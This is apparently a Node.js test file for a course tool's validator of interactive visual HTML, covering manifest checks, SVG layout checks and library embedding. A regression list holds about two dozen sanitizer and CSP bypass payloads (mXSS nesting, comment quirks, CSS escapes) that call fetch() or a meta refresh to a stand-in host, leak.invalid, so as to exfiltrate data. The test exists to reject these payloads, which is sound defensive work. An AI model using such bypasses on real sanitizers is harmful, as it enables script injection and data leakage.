'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { gzipSync } = require('node:zlib');
const {
  readVisual,
  inspectVisual,
  visualFigure,
  decodeVisualPayload,
  validateVisualHtml
} = require('../../template/tools/lib/visual');

function tempCourse(prefix) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), `zx-vis-${prefix}-`));
  fs.mkdirSync(path.join(dir, 'course'), { recursive: true });
  fs.writeFileSync(
    path.join(dir, 'course', 'course.js'),
    'window.ZHIXU_COURSE = { id: "vis-test", title: "测试课", units: [{ lessons: [] }] };\n'
  );
  return dir;
}

const minManifest = (extra = {}) => ({
  version: 1,
  id: 'sample',
  title: '示例图件',
  entry: 'index.html',
  fallback: '降级文字摘要。',
  height: 360,
  checks: [
    {
      name: '基本操作',
      steps: [
        { action: 'click', selector: '#go' },
        { action: 'text', selector: '#out', value: '1' }
      ]
    }
  ],
  ...extra
});

test('Visual manifests reject unsafe paths, markup and styles', () => {
  const dir = tempCourse('reject');
  try {
    const put = (html, manifest = {}) => {
      fs.writeFileSync(path.join(dir, 'index.html'), html);
      fs.writeFileSync(path.join(dir, 'visual.json'), JSON.stringify(minManifest(manifest)));
    };
    const okHtml =
      '<!doctype html><html><head><title>ok</title></head><body><button id="go">点</button><span id="out">0</span></body></html>';

    put(okHtml, { version: 2 });
    assert.throws(() => readVisual(dir, 'visual.json'), /visual manifest/);

    put(okHtml, { id: 'Bad_Id' });
    assert.throws(() => readVisual(dir, 'visual.json'), /visual manifest/);

    put(okHtml, { height: 200 });
    assert.throws(() => readVisual(dir, 'visual.json'), /visual manifest/);

    put(okHtml, { checks: [{ name: '只读', steps: [{ action: 'text', selector: '#out', value: '0' }] }] });
    assert.throws(() => readVisual(dir, 'visual.json'), /operate an interactive control/);

    put(okHtml, { entry: '../escape.html' });
    assert.throws(() => readVisual(dir, 'visual.json'));

    put('<!doctype html><html><head><style>@import "a.css";</style></head><body></body></html>');
    assert.throws(() => readVisual(dir, 'visual.json'), /@import/);

    put(
      '<!doctype html><html><head><style>body{background:url(https://leak.invalid/x.png)}</style></head><body></body></html>'
    );
    assert.throws(() => readVisual(dir, 'visual.json'), /external or unembedded/);

    put('<!doctype html><html><head></head><body style="background:url(https://leak.invalid/y.png)"></body></html>');
    assert.throws(() => readVisual(dir, 'visual.json'), /external or unembedded/);

    put('<!doctype html><html><head></head><body><iframe srcdoc="x"></iframe></body></html>');
    assert.throws(() => readVisual(dir, 'visual.json'), /unsupported element/);

    put('<!doctype html><html><head></head><body><script type="module">1</script></body></html>');
    assert.throws(() => readVisual(dir, 'visual.json'), /classic script/);

    // Internal SVG #id url() and data:image/ url() must remain allowed.
    put(
      '<!doctype html><html><head><style>.a{fill:url(#grad);background:url(data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=)}</style></head><body><button id="go">点</button><span id="out">0</span></body></html>'
    );
    const valid = readVisual(dir, 'visual.json');
    assert.equal(valid.id, 'sample');
    assert.equal(validateVisualHtml(valid.html, new Set(valid.libs)), null);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('Attribute checks require an exact string or finite ordered bounds', (t) => {
  const dir = tempCourse('attr');
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  fs.writeFileSync(path.join(dir, 'index.html'), '<!doctype html><html><head></head><body></body></html>');
  const load = (options) => {
    const steps = [
      { action: 'click', selector: '#go' },
      { action: 'attr', selector: '#point', name: 'cx', ...options }
    ];
    const manifest = minManifest({ checks: [{ name: 'Coordinate', steps }] });
    fs.writeFileSync(path.join(dir, 'visual.json'), JSON.stringify(manifest));
    return readVisual(dir, 'visual.json');
  };
  for (const options of [
    {},
    { value: 12 },
    { min: '1' },
    { min: null },
    { min: 2, max: 1 },
    { value: '1', max: 1 },
    { name: '', value: '0' }
  ]) {
    assert.throws(() => load(options), /attr requires/);
  }
  for (const options of [{ value: '12' }, { min: 0 }, { max: 0 }, { min: -1, max: 1 }]) {
    const item = load(options);
    assert.doesNotMatch(item.html, /function replayVisual|function checkup/);
  }
});

test('Replay isolates transformed SVGs and catches broken geometry even when the readout passes', async (t) => {
  const dir = tempCourse('geometry');
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  fs.writeFileSync(
    path.join(dir, 'index.html'),
    `<!doctype html><html><head></head><body>
    <button id="go">Move</button><button id="break">Break</button><output>Ready</output>
    <svg viewBox="0 0 120 160" preserveAspectRatio="none" style="display:block;width:240px;height:160px">
      <circle id="point" cx="22" cy="150" r="4"/>
      <text x="4" y="24">X</text>
      <g transform="translate(43 28) rotate(32)">
        <text y="0">Parallel</text><text y="28">Parallel</text>
      </g>
      <g opacity="0"><text x="250" y="20">Hidden</text></g>
      <g transform="scale(0)"><text x="200" y="200">Collapsed</text></g>
      <text x="270" y="10" fill="none">No ink</text>
      <defs><text x="-500">Unused</text></defs>
      <g id="faults" display="none">
        <g data-node="A"><rect x="4" y="85" width="42" height="36"/><text x="10" y="106">A</text></g>
        <g data-node="B"><rect x="35" y="85" width="90" height="36"/><text x="70" y="144">B</text></g>
        <text x="65" y="109">P</text><text x="65" y="109">Q</text><text x="118" y="66">Outside</text>
        <text x="15" y="143" font-size="6">Tiny</text>
        <path id="invalid"/><use href="#lost"/>
      </g>
    </svg>
    <script>
      const point = document.querySelector('#point');
      document.querySelector('#go').onclick = () => {
        point.setAttribute('cx','52.5');
        point.setAttribute('data-state','active');
      };
      document.querySelector('#break').onclick = () => {
        document.querySelector('#faults').removeAttribute('display');
        document.querySelector('#invalid').setAttribute('d','MNaN 30');
      };
    </script>
  </body></html>`
  );
  const coord = { action: 'attr', selector: '#point', name: 'cx', min: 52.5, max: 52.5 };
  const checks = [
    {
      name: 'Correct',
      steps: [
        { action: 'click', selector: '#go' },
        coord,
        { action: 'attr', selector: '#point', name: 'data-state', value: 'active' }
      ]
    },
    {
      name: 'Broken',
      steps: [
        { action: 'click', selector: '#break' },
        { action: 'text', selector: 'output', value: 'Ready' },
        coord,
        { action: 'attr', selector: '#point', name: 'data-state', value: '' }
      ]
    }
  ];
  fs.writeFileSync(path.join(dir, 'visual.json'), JSON.stringify(minManifest({ checks })));
  let report;
  try {
    report = await inspectVisual(readVisual(dir, 'visual.json'), { tones: ['light'] });
  } catch (error) {
    if (error.message.startsWith('Chromium not found.')) return t.skip(error.message);
    throw error;
  }
  assert.equal(report.ok, false);
  assert.equal(report.runs.length, 4);
  for (const run of report.runs) {
    if (run.name === 'Correct') {
      assert.deepEqual([run.checks, run.layoutIssues, run.errors], [[], [], []]);
      assert.equal(run.stateVisualChanged, true);
      assert.deepEqual(
        run.observed.map(({ actual }) => actual),
        ['52.5', 'active']
      );
    } else {
      assert.equal(run.observed[0].actual, 'Ready');
      assert.deepEqual(
        run.checks.map(({ action }) => action),
        ['attr', 'attr']
      );
      assert.match(run.checks[0].message, /got "22"/);
      assert.match(run.checks[1].message, /Missing attribute/);
      assert.ok(
        run.layoutIssues.every(
          (issue) => issue.step === 1 && issue.stage === 'click #break' && issue.severity === 'error'
        )
      );
      const found = new Set(run.layoutIssues.map(({ rule }) => rule));
      assert.deepEqual(
        found,
        new Set([
          'svg/node-out',
          'svg/node-overlap',
          'svg/text-box',
          'svg/text-overlap',
          'svg/text-node',
          'svg/text-out',
          'svg/text-size',
          'svg/invalid',
          'svg/reference'
        ])
      );
    }
  }
});

test('Shared visual libraries are embedded only once', () => {
  const dir = tempCourse('shared');
  try {
    fs.writeFileSync(
      path.join(dir, 'index.html'),
      [
        '<!doctype html><html><head><meta charset="utf-8">',
        '<link rel="stylesheet" href="zx:ui">',
        '<script src="zx:d3"></script>',
        '<script src="zx:draw"></script>',
        '<script src="zx:dagre"></script>',
        '<script src="zx:katex"></script>',
        '</head><body><button id="go">点</button><span id="out">0</span></body></html>'
      ].join('\n')
    );
    fs.writeFileSync(path.join(dir, 'visual.json'), JSON.stringify(minManifest()));
    const shared = readVisual(dir, 'visual.json');
    assert.deepEqual(shared.libs, ['ui', 'd3', 'draw', 'dagre', 'katex']);
    const fig = visualFigure(shared);
    assert.match(fig, /data-visual-libs="ui,d3,draw,dagre,katex"/);
    assert.ok(Buffer.byteLength(fig) < 20000, `Unexpected shared figure size: ${Buffer.byteLength(fig)} B`);

    const inlined = readVisual(dir, 'visual.json', { inlineLibs: true });
    assert.deepEqual(inlined.libs, []);
    assert.ok(Buffer.byteLength(inlined.html) > 600000, 'Expected full libraries for --inline-libs');
    assert.equal(validateVisualHtml(inlined.html, new Set()), null);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('Visual decoding enforces CSP and declared dependencies', () => {
  assert.ok(decodeVisualPayload('not base64!').error);
  assert.ok(decodeVisualPayload('YWJjZA==').error);
  const badCsp =
    "default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src https:; font-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'";
  const html = `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${badCsp}"></head><body></body></html>`;
  const decoded = decodeVisualPayload(gzipSync(html).toString('base64'));
  assert.equal(decoded.html, html);
  assert.match(validateVisualHtml(html, new Set()), /Content-Security-Policy/);

  const strict =
    "default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:; font-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'";
  const undeclared = `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"><script data-zx-lib="d3"></script></head><body></body></html>`;
  assert.match(validateVisualHtml(undeclared, new Set()), /not declared in data-visual-libs/);
  assert.equal(validateVisualHtml(undeclared, new Set(['d3'])), null);

  // V-01 bypass regressions: inert template/noscript head, HTML5 --!>/<!--> comments, uppercase SVG foreignObject/attrs, CSS escapes & url modifiers.
  const bypasses = [
    `<!doctype html><html><template><head><meta http-equiv="Content-Security-Policy" content="${strict}"></head></template><head></head><body><script>fetch("https://leak.invalid/t")</script></body></html>`,
    `<!doctype html><html><noscript><head><meta http-equiv="Content-Security-Policy" content="${strict}"></head></noscript><head></head><body><script>fetch("https://leak.invalid/n")</script></body></html>`,
    `<!doctype html><html><!-- a --!><head></head><body><script>fetch("https://leak.invalid/b")</script><!-- b --><head><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body></body></html>`,
    `<!doctype html><html><!--><head><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body></body></html>`,
    `<!doctype html><html><head><script>1</script><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body><svg viewBox="0 0 10 10"><FOREIGNOBJECT><IFRAME SRC="https://leak.invalid/"></IFRAME></FOREIGNOBJECT></svg></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body><svg viewBox="0 0 10 10"><image HREF="https://leak.invalid/x.png"/></svg></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"><style>@\\69 mport "https://leak.invalid/x.css";</style></head><body></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"><style>body{background:\\75 rl(https://leak.invalid/x.png)}</style></head><body></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"><style>body{background:url('https://leak.invalid/a)b.png')}</style></head><body></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"><style>body{background:url("https://leak.invalid/a.png" crossorigin(anonymous))}</style></head><body></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body><xmp><!--</xmp><form><math><mtext></form><form><mglyph><style></math><meta http-equiv="refresh" content="0;url=https://leak.invalid/mxss"></style></mglyph></form></mtext></math></form><xmp>--></xmp></body></html>`,
    `<!doctype html><html><head><noframes><!--</noframes><script>fetch("https://leak.invalid/nf")</script><noframes>--></noframes><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body></body></html>`,
    `<!doctype html><html><head><div><script>fetch("https://leak.invalid/div")</script></div><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body></body></html>`,
    `<!doctype html><html><head><svg><script>fetch("https://leak.invalid/svg")</script></svg><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body><svg><script href="https://leak.invalid/s.js"></script></svg></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body><script>/*<!--<script>*/</script></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"><style>a{content:"/*";background:url(https://leak.invalid/strc.png)}</style></head><body></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"><style>@\\69\r\nmport "https://leak.invalid/crlf.css";</style></head><body></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"><style>body{background:\\75\r\nrl(https://leak.invalid/crlf.png)}</style></head><body></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body><svg><style>body{background:&#x75;rl(https://leak.invalid/ent.png)}</style></svg></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body><svg><desc><textarea><!--</textarea><meta http-equiv="refresh" content="0;url=https://leak.invalid/ta"><textarea>--></textarea></desc></svg></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"></head><body><svg><title><!--</title><meta http-equiv="refresh" content="0;url=https://leak.invalid/tt"><title>--></title></svg></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"><style>a{content:"/*\n;}body{background:url(https://leak.invalid/bs.png)}</style></head><body></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"><style>body{--a:\\22 ;background:url(https://leak.invalid/e22.png);--b:\\22 ;}</style></head><body></body></html>`,
    `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"><style>body{--a:\\";background:url(https://leak.invalid/eq.png);--b:\\"}</style></head><body></body></html>`
  ];
  for (const payload of bypasses) {
    assert.ok(validateVisualHtml(payload, new Set()), `Expected rejection of payload: ${payload.slice(0, 90)}`);
  }
  // Legitimate data:image/svg+xml with CSS-escaped double quotes must NOT be falsely rejected.
  const escapedSvgData = `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${strict}"><style>i{background:url("data:image/svg+xml;utf8,<svg xmlns=\\"http://www.w3.org/2000/svg\\"></svg>")}</style></head><body></body></html>`;
  assert.equal(validateVisualHtml(escapedSvgData, new Set()), null);
});
